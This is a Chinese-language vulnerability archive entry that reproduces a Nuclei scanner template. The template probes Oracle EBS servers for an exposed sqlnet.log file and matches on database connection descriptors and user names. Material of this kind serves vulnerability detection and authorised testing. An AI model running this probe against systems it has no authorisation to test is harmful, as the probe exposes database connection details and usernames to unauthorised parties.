---
title: 'oracle-ebs-sqllog-disclosure: Oracle EBS - SQL Log Disclosure'
cve: ''
severity: 中危
type: ''
vendor: oracle
product: Oracle EBS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/logs/oracle-ebs-sqllog-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/qDRRRM4M2UagFoW-Pu3_CDqsAfAbEP2mYW_uDz0uhT9DPq3pFJA-RA174FLRoEDWDSRPArB-XMB5eIHSXX4Nw8FhKrfDMysjq2QN
references:
- https://docs.horizon3.ai/knowledge_base/weaknesses/H3-2025-0045/
- https://github.com/ping-0day/templates/blob/main/oracle-ebs-sqllog-disclosure.yaml
---

# oracle-ebs-sqllog-disclosure: Oracle EBS - SQL Log Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/qDRRRM4M2UagFoW-Pu3_CDqsAfAbEP2mYW_uDz0uhT9DPq3pFJA-RA174FLRoEDWDSRPArB-XMB5eIHSXX4Nw8FhKrfDMysjq2QN) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Oracle EBS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

An Oracle EBS SQL log was discovered.

## PoC

```yaml
id: oracle-ebs-sqllog-disclosure

info:
  name: Oracle EBS - SQL Log Disclosure
  author: dhiyaneshDk
  severity: medium
  description: An Oracle EBS SQL log was discovered.
  reference:
    - https://the-infosec.com/2017/03/29/do-you-know-what-your-erp-is-telling-us/
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N
    cvss-score: 5.3
    cwe-id: CWE-200
  metadata:
    max-request: 1
  tags: oracle,ebs,logs,exposure,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/OA_HTML/bin/sqlnet.log'

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "DESCRIPTION="
          - "USER="
        part: body

      - type: word
        words:
          - "text/plain"
        part: header

      - type: status
        status:
          - 200
# digest: 490a00463044022047e3f2a064508b4d747e4c3e636b6383c965eb1920e51cfe4c9c385cab36cefb022064d284f43bfe57927dbcc8ce006dad628291fd21c8ed3387da6e88c576f45276:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_oracle-ebs-sqllog-disclosure-oracle-ebs-sql-log-disclosure.yaml`](../../pocs/2025/2025_oracle-ebs-sqllog-disclosure-oracle-ebs-sql-log-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/logs/oracle-ebs-sqllog-disclosure.yaml
- https://docs.horizon3.ai/knowledge_base/weaknesses/H3-2025-0045/
- https://github.com/ping-0day/templates/blob/main/oracle-ebs-sqllog-disclosure.yaml
